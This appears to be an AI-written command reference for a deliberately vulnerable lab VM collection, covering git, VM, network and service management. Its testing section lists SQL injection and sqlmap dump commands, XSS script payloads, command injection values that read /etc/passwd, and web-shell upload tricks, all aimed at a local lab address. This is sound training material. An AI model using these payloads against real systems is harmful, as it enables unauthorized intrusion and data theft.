# Vulnerable OS Collection - Command Reference Guide

Complete command reference with practical examples for working with the Vulnerable OS Collection project.

## Table of Contents

1. [Git Commands](#git-commands)
2. [VM Management Commands](#vm-management-commands)
3. [Network Configuration](#network-configuration)
4. [Application Access](#application-access)
5. [Testing and Exploitation](#testing-and-exploitation)
6. [System Administration](#system-administration)
7. [Troubleshooting Commands](#troubleshooting-commands)

---

## Git Commands

### Repository Setup

#### Clone Repository
```bash
# Clone the Vulnerable OS Collection repository
git clone http://local_proxy@127.0.0.1:19984/git/siddeyg/vulnoscollection

# Alternative: Clone from GitHub (if available)
git clone https://github.com/siddeyg/vulnoscollection.git

# Clone to specific directory
git clone https://github.com/siddeyg/vulnoscollection.git ~/security/vulnos
```

#### Check Repository Status
```bash
# View current status
git status

# View current branch
git branch

# View all branches (local and remote)
git branch -a

# View commit history
git log --oneline --graph --all
```

**Example Output:**
```
On branch claude/project-analysis-docs-01PswQwcon5yHM3kNfzRwbr1
nothing to commit, working tree clean
```

### Branch Operations

#### Create and Switch Branches
```bash
# Create new branch
git branch feature/new-documentation

# Switch to branch
git checkout feature/new-documentation

# Create and switch in one command
git checkout -b feature/updated-manuals

# Switch back to main branch
git checkout main
```

#### View Branch Information
```bash
# List local branches
git branch

# List remote branches
git branch -r

# View current branch
git rev-parse --abbrev-ref HEAD
```

### Working with Changes

#### View Changes
```bash
# View unstaged changes
git diff

# View staged changes
git diff --staged

# View changes in specific file
git diff README.rst

# View changes between branches
git diff main..feature-branch
```

#### Stage and Commit
```bash
# Stage specific file
git add README.rst

# Stage all changes
git add .

# Stage PDF files
git add Manuals/*.pdf

# Commit with message
git commit -m "Add comprehensive documentation"

# Commit with multi-line message
git commit -m "$(cat <<'EOF'
Add project analysis documentation

- Created claude.md with deep analysis
- Added docs/ directory structure
- Created command reference guide
- Added German language article
EOF
)"

# View commit history
git log --oneline -n 5
```

#### Push and Pull
```bash
# Push to remote branch
git push -u origin claude/project-analysis-docs-01PswQwcon5yHM3kNfzRwbr1

# Pull latest changes
git pull origin main

# Fetch without merging
git fetch origin

# Force push (use cautiously)
git push --force-with-lease origin branch-name
```

### Repository Information

```bash
# View remote URLs
git remote -v

# Show repository configuration
git config --list

# View recent commits with details
git log --stat -n 3

# Search commit messages
git log --grep="documentation"

# View file history
git log --follow -- README.rst
```

---

## VM Management Commands

### VirtualBox Commands

#### List Virtual Machines
```bash
# List all VMs
VBoxManage list vms

# List running VMs
VBoxManage list runningvms

# Show VM details
VBoxManage showvminfo "Command Injection OS"
```

**Example Output:**
```
"Command Injection OS" {a1b2c3d4-e5f6-7890-abcd-ef1234567890}
"SQLi OS" {b2c3d4e5-f6a7-8901-bcde-f12345678901}
```

#### Import OVF/OVA
```bash
# Import OVF file
VBoxManage import /path/to/CommandInjection-OS.ova

# Import with custom settings
VBoxManage import /path/to/AFU-OS.ova \
  --vsys 0 --vmname "File Upload OS" \
  --memory 2048 \
  --cpus 2

# Import and configure network
VBoxManage import /path/to/XSS-OS.ova \
  --vsys 0 --vmname "XSS OS" \
  --vsys 0 --unit 6 --network "Host-only Adapter"
```

#### Start and Stop VMs
```bash
# Start VM in headless mode
VBoxManage startvm "Command Injection OS" --type headless

# Start VM with GUI
VBoxManage startvm "SQLi OS" --type gui

# Pause VM
VBoxManage controlvm "XSS OS" pause

# Resume VM
VBoxManage controlvm "XSS OS" resume

# Shutdown VM gracefully
VBoxManage controlvm "AFU OS" acpipowerbutton

# Force power off
VBoxManage controlvm "Command Injection OS" poweroff
```

#### Snapshot Management
```bash
# Create snapshot
VBoxManage snapshot "Command Injection OS" take "fresh_install" \
  --description "Clean installation before testing"

# List snapshots
VBoxManage snapshot "Command Injection OS" list

# Restore snapshot
VBoxManage snapshot "Command Injection OS" restore "fresh_install"

# Delete snapshot
VBoxManage snapshot "Command Injection OS" delete "old_snapshot"
```

#### Network Configuration
```bash
# Configure host-only adapter
VBoxManage modifyvm "Command Injection OS" --nic1 hostonly

# Set specific host-only network
VBoxManage modifyvm "Command Injection OS" --hostonlyadapter1 vboxnet0

# Configure NAT
VBoxManage modifyvm "SQLi OS" --nic1 nat

# Configure bridged adapter
VBoxManage modifyvm "XSS OS" --nic1 bridged --bridgeadapter1 eth0

# Add port forwarding (NAT)
VBoxManage modifyvm "AFU OS" natpf1 "http,tcp,,8080,,80"
VBoxManage modifyvm "AFU OS" natpf1 "ssh,tcp,,2222,,22"
```

### VMware Commands

#### List Virtual Machines
```bash
# List all VMs (Linux)
vmrun list

# List running VMs
vmrun list | grep -v "Total running VMs"
```

#### Start and Stop VMs
```bash
# Start VM
vmrun start /path/to/Command-Injection-OS.vmx

# Start VM without GUI
vmrun start /path/to/Command-Injection-OS.vmx nogui

# Stop VM
vmrun stop /path/to/Command-Injection-OS.vmx

# Soft shutdown
vmrun stop /path/to/Command-Injection-OS.vmx soft

# Suspend VM
vmrun suspend /path/to/Command-Injection-OS.vmx

# Reset VM
vmrun reset /path/to/Command-Injection-OS.vmx
```

#### Snapshot Management
```bash
# Create snapshot
vmrun snapshot /path/to/SQLi-OS.vmx "fresh_install"

# List snapshots
vmrun listSnapshots /path/to/SQLi-OS.vmx

# Restore snapshot
vmrun revertToSnapshot /path/to/SQLi-OS.vmx "fresh_install"

# Delete snapshot
vmrun deleteSnapshot /path/to/SQLi-OS.vmx "old_snapshot"
```

---

## Network Configuration

### Check VM Network Settings

#### From Host Machine
```bash
# VirtualBox: List host-only networks
VBoxManage list hostonlyifs

# VirtualBox: Create host-only network
VBoxManage hostonlyif create

# VirtualBox: Configure DHCP
VBoxManage dhcpserver add --ifname vboxnet0 \
  --ip 192.168.56.1 --netmask 255.255.255.0 \
  --lowerip 192.168.56.100 --upperip 192.168.56.200

# Check firewall status (Linux)
sudo ufw status

# Allow traffic to host-only network
sudo ufw allow from 192.168.56.0/24
```

#### From Guest VM (Ubuntu)
```bash
# Check IP address
ip addr show

# Alternative: ifconfig
ifconfig

# Check network interfaces
ip link show

# View routing table
ip route show

# Test connectivity to host
ping -c 4 192.168.56.1

# Check DNS resolution
nslookup google.com

# View network configuration
cat /etc/network/interfaces

# Restart networking (older Ubuntu)
sudo service networking restart

# Restart networking (newer Ubuntu)
sudo systemctl restart networking
```

**Example Output:**
```
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500
    inet 192.168.56.101/24 brd 192.168.56.255 scope global eth0
```

### Configure Static IP

```bash
# Edit network configuration (Ubuntu 16.04 and earlier)
sudo nano /etc/network/interfaces

# Add configuration:
# auto eth0
# iface eth0 inet static
#   address 192.168.56.101
#   netmask 255.255.255.0
#   gateway 192.168.56.1
#   dns-nameservers 8.8.8.8 8.8.4.4

# Restart networking
sudo ifdown eth0 && sudo ifup eth0

# For Ubuntu 18.04+ using Netplan
sudo nano /etc/netplan/01-netcfg.yaml

# Add configuration:
# network:
#   version: 2
#   ethernets:
#     eth0:
#       addresses: [192.168.56.101/24]
#       gateway4: 192.168.56.1
#       nameservers:
#         addresses: [8.8.8.8, 8.8.4.4]

# Apply netplan configuration
sudo netplan apply
```

---

## Application Access

### Web Browser Access

```bash
# From host machine, access VM web applications
# Replace IP with your VM's IP address

# Access main dashboard/index
firefox http://192.168.56.101

# Access specific vulnerable application
firefox http://192.168.56.101/lotuscms

# Access with specific port
firefox http://192.168.56.101:8080

# Command line web access with curl
curl http://192.168.56.101

# Save response to file
curl -o response.html http://192.168.56.101/vulnerable-app

# Follow redirects
curl -L http://192.168.56.101/app

# View response headers
curl -I http://192.168.56.101
```

### SSH Access (if enabled)

```bash
# SSH into VM (default credentials)
ssh SecurityTube@192.168.56.101
# Password: 123321

# SSH with verbose output
ssh -v SecurityTube@192.168.56.101

# SSH with port forwarding
ssh -L 8080:localhost:80 SecurityTube@192.168.56.101

# Copy files to VM
scp /path/to/file SecurityTube@192.168.56.101:/home/SecurityTube/

# Copy files from VM
scp SecurityTube@192.168.56.101:/var/log/apache2/access.log ./
```

### Service Management on Guest VM

```bash
# Check Apache status
sudo service apache2 status

# Start Apache
sudo service apache2 start

# Stop Apache
sudo service apache2 stop

# Restart Apache
sudo service apache2 restart

# Check MySQL status
sudo service mysql status

# Start MySQL
sudo service mysql start

# View running services
sudo systemctl list-units --type=service --state=running

# Check which services are listening
sudo netstat -tlnp

# Alternative: using ss
sudo ss -tlnp
```

**Example Output:**
```
tcp  LISTEN  0  80  *:80  *:*  users:(("apache2",pid=1234))
tcp  LISTEN  0  128 *:3306 *:* users:(("mysqld",pid=5678))
```

---

## Testing and Exploitation

### SQL Injection Testing

#### Manual Testing
```bash
# Test for SQL injection with curl
curl "http://192.168.56.101/vulnerable-app/index.php?id=1'"

# Test UNION-based injection
curl "http://192.168.56.101/app/index.php?id=1 UNION SELECT 1,2,3--"

# Save response for analysis
curl "http://192.168.56.101/app/search.php?q=test'" -o sqli-test.html

# POST request testing
curl -X POST -d "username=admin'--&password=test" \
  http://192.168.56.101/login.php
```

#### SQLMap Usage
```bash
# Basic SQLMap scan
sqlmap -u "http://192.168.56.101/vulnerable.php?id=1"

# Scan with database enumeration
sqlmap -u "http://192.168.56.101/vulnerable.php?id=1" --dbs

# Dump specific database
sqlmap -u "http://192.168.56.101/vulnerable.php?id=1" \
  -D database_name --dump

# Scan POST request
sqlmap -u "http://192.168.56.101/login.php" \
  --data="username=admin&password=test"

# Use cookies
sqlmap -u "http://192.168.56.101/app.php?id=1" \
  --cookie="PHPSESSID=abc123"

# Batch mode (non-interactive)
sqlmap -u "http://192.168.56.101/vulnerable.php?id=1" --batch
```

### XSS Testing

```bash
# Test reflected XSS
curl "http://192.168.56.101/search.php?q=<script>alert('XSS')</script>"

# Test with URL encoding
curl "http://192.168.56.101/search.php?q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E"

# POST request XSS test
curl -X POST -d "comment=<script>alert('XSS')</script>" \
  http://192.168.56.101/comment.php

# Test stored XSS by viewing page
firefox "http://192.168.56.101/comments.php"
```

### Command Injection Testing

```bash
# Test basic command injection
curl "http://192.168.56.101/ping.php?host=127.0.0.1;id"

# Test with command chaining
curl "http://192.168.56.101/ping.php?host=127.0.0.1%26%26whoami"

# Test with pipe
curl "http://192.168.56.101/ping.php?host=127.0.0.1|cat%20/etc/passwd"

# Test with backticks
curl "http://192.168.56.101/exec.php?cmd=\`id\`"
```

### File Upload Testing

```bash
# Upload file using curl
curl -F "file=@shell.php" http://192.168.56.101/upload.php

# Upload with additional parameters
curl -F "file=@shell.php" -F "submit=Upload" \
  http://192.168.56.101/upload.php

# Test file upload with name manipulation
curl -F "file=@shell.php.jpg" http://192.168.56.101/upload.php

# Upload with custom Content-Type
curl -F "file=@shell.php;type=image/jpeg" \
  http://192.168.56.101/upload.php
```

### Network Traffic Analysis

```bash
# Capture traffic with tcpdump (on guest VM)
sudo tcpdump -i eth0 -w capture.pcap

# Capture HTTP traffic only
sudo tcpdump -i eth0 -A 'tcp port 80'

# View captured traffic with Wireshark
wireshark capture.pcap

# Use tshark for command-line analysis
tshark -r capture.pcap -Y "http.request"
```

---

## System Administration

### VM Guest Operations

#### User Management
```bash
# Login as SecurityTube user
# Username: SecurityTube
# Password: 123321

# Switch to root (if needed)
sudo su -

# Change password
passwd

# Add new user
sudo adduser pentester

# Grant sudo privileges
sudo usermod -aG sudo pentester
```

#### File System Operations
```bash
# Navigate to web root
cd /var/www/html

# List vulnerable applications
ls -la /var/www/html/

# View application files
ls -R /var/www/html/vulnerable-app/

# Check disk usage
df -h

# Check directory size
du -sh /var/www/html/*

# Find files modified recently
find /var/www/html -type f -mtime -7

# Search for specific files
find /var/www/html -name "*.php"
```

#### Log Management
```bash
# View Apache access log
sudo tail -f /var/log/apache2/access.log

# View Apache error log
sudo tail -f /var/log/apache2/error.log

# View MySQL logs
sudo tail -f /var/log/mysql/error.log

# View system logs
sudo tail -f /var/log/syslog

# Search logs for specific pattern
sudo grep "error" /var/log/apache2/error.log

# Clear log file (for testing)
sudo truncate -s 0 /var/log/apache2/access.log
```

#### Database Operations
```bash
# Connect to MySQL
mysql -u root -p

# Show databases
mysql -u root -p -e "SHOW DATABASES;"

# Dump database
mysqldump -u root -p database_name > backup.sql

# Restore database
mysql -u root -p database_name < backup.sql

# Reset MySQL root password (if needed)
sudo mysql_secure_installation
```

---

## Troubleshooting Commands

### VM Not Booting

```bash
# VirtualBox: Check VM state
VBoxManage showvminfo "Command Injection OS" | grep State

# Reset VM
VBoxManage controlvm "Command Injection OS" reset

# Check VM logs
VBoxManage showvminfo "Command Injection OS" --log 0

# Verify hardware virtualization
VBoxManage showvminfo "Command Injection OS" | grep "Hardware"
```

### Network Issues

```bash
# From guest VM: Test connectivity
ping -c 4 192.168.56.1

# Test DNS
ping -c 4 google.com

# Check if Apache is running
sudo systemctl status apache2

# Check if port 80 is listening
sudo netstat -tlnp | grep :80

# Restart network service
sudo systemctl restart networking

# Flush DNS cache (host machine - Linux)
sudo systemd-resolve --flush-caches

# Check firewall (guest VM)
sudo ufw status
```

### Web Application Not Accessible

```bash
# Check Apache status
sudo service apache2 status

# Restart Apache
sudo service apache2 restart

# Check Apache configuration
sudo apache2ctl configtest

# View Apache error log
sudo tail -30 /var/log/apache2/error.log

# Check file permissions
ls -la /var/www/html/

# Fix permissions if needed
sudo chown -R www-data:www-data /var/www/html/
sudo chmod -R 755 /var/www/html/
```

### Performance Issues

```bash
# Check memory usage (guest VM)
free -h

# Check CPU usage
top

# More detailed resource monitor
htop

# Check running processes
ps aux | grep apache2

# Kill hung process
sudo kill -9 <PID>

# Restart services
sudo service apache2 restart
sudo service mysql restart
```

### Snapshot and Restore

```bash
# VirtualBox: Create recovery snapshot
VBoxManage snapshot "Command Injection OS" take "pre-testing" \
  --description "Before starting penetration tests"

# List all snapshots
VBoxManage snapshot "Command Injection OS" list

# Restore to clean state
VBoxManage snapshot "Command Injection OS" restore "pre-testing"

# Delete old snapshots to save space
VBoxManage snapshot "Command Injection OS" delete "old-snapshot-name"
```

---

## Advanced Commands

### Automated Testing Scripts

#### Bash Script: Test All Applications
```bash
#!/bin/bash
# test-all-apps.sh

VM_IP="192.168.56.101"
APPS=("lotuscms" "joomla" "dvwa" "webmin")

echo "Testing all applications on $VM_IP"

for app in "${APPS[@]}"; do
    echo "Testing $app..."
    response=$(curl -s -o /dev/null -w "%{http_code}" "http://$VM_IP/$app/")

    if [ "$response" == "200" ]; then
        echo "✓ $app is accessible"
    else
        echo "✗ $app returned HTTP $response"
    fi
done
```

#### Usage:
```bash
chmod +x test-all-apps.sh
./test-all-apps.sh
```

### Environment Reset Script

```bash
#!/bin/bash
# reset-environment.sh

VM_NAME="Command Injection OS"
SNAPSHOT_NAME="fresh_install"

echo "Resetting $VM_NAME to $SNAPSHOT_NAME..."

# Stop VM if running
VBoxManage controlvm "$VM_NAME" poweroff 2>/dev/null

# Wait for shutdown
sleep 5

# Restore snapshot
VBoxManage snapshot "$VM_NAME" restore "$SNAPSHOT_NAME"

# Start VM
VBoxManage startvm "$VM_NAME" --type headless

echo "VM reset complete!"
```

---

## Quick Reference Card

### Essential Commands

```bash
# Clone repository
git clone <repo-url>

# Import VM
VBoxManage import /path/to/vm.ova

# Start VM
VBoxManage startvm "VM Name" --type headless

# Access web apps
firefox http://192.168.56.101

# SSH to VM
ssh SecurityTube@192.168.56.101  # Password: 123321

# Create snapshot
VBoxManage snapshot "VM Name" take "snapshot-name"

# Restore snapshot
VBoxManage snapshot "VM Name" restore "snapshot-name"

# Check VM status
VBoxManage list runningvms
```

---

## Command Cheat Sheet by Category

| Category | Command | Description |
|----------|---------|-------------|
| **Git** | `git clone <url>` | Clone repository |
| | `git status` | Check status |
| | `git commit -m "msg"` | Commit changes |
| **VM** | `VBoxManage list vms` | List all VMs |
| | `VBoxManage startvm` | Start VM |
| | `VBoxManage controlvm poweroff` | Stop VM |
| **Network** | `ip addr show` | Show IP address |
| | `ping <ip>` | Test connectivity |
| | `netstat -tlnp` | Show listening ports |
| **Web** | `curl <url>` | Access URL |
| | `firefox <url>` | Open in browser |
| **Services** | `sudo service apache2 restart` | Restart Apache |
| | `sudo service mysql status` | Check MySQL |
| **Testing** | `sqlmap -u <url>` | SQL injection test |
| | `tcpdump -i eth0` | Capture traffic |

---

**Document Version:** 1.0
**Last Updated:** November 16, 2025
**Maintained By:** Claude Documentation Team

For more information, see [Documentation Index](index.md)
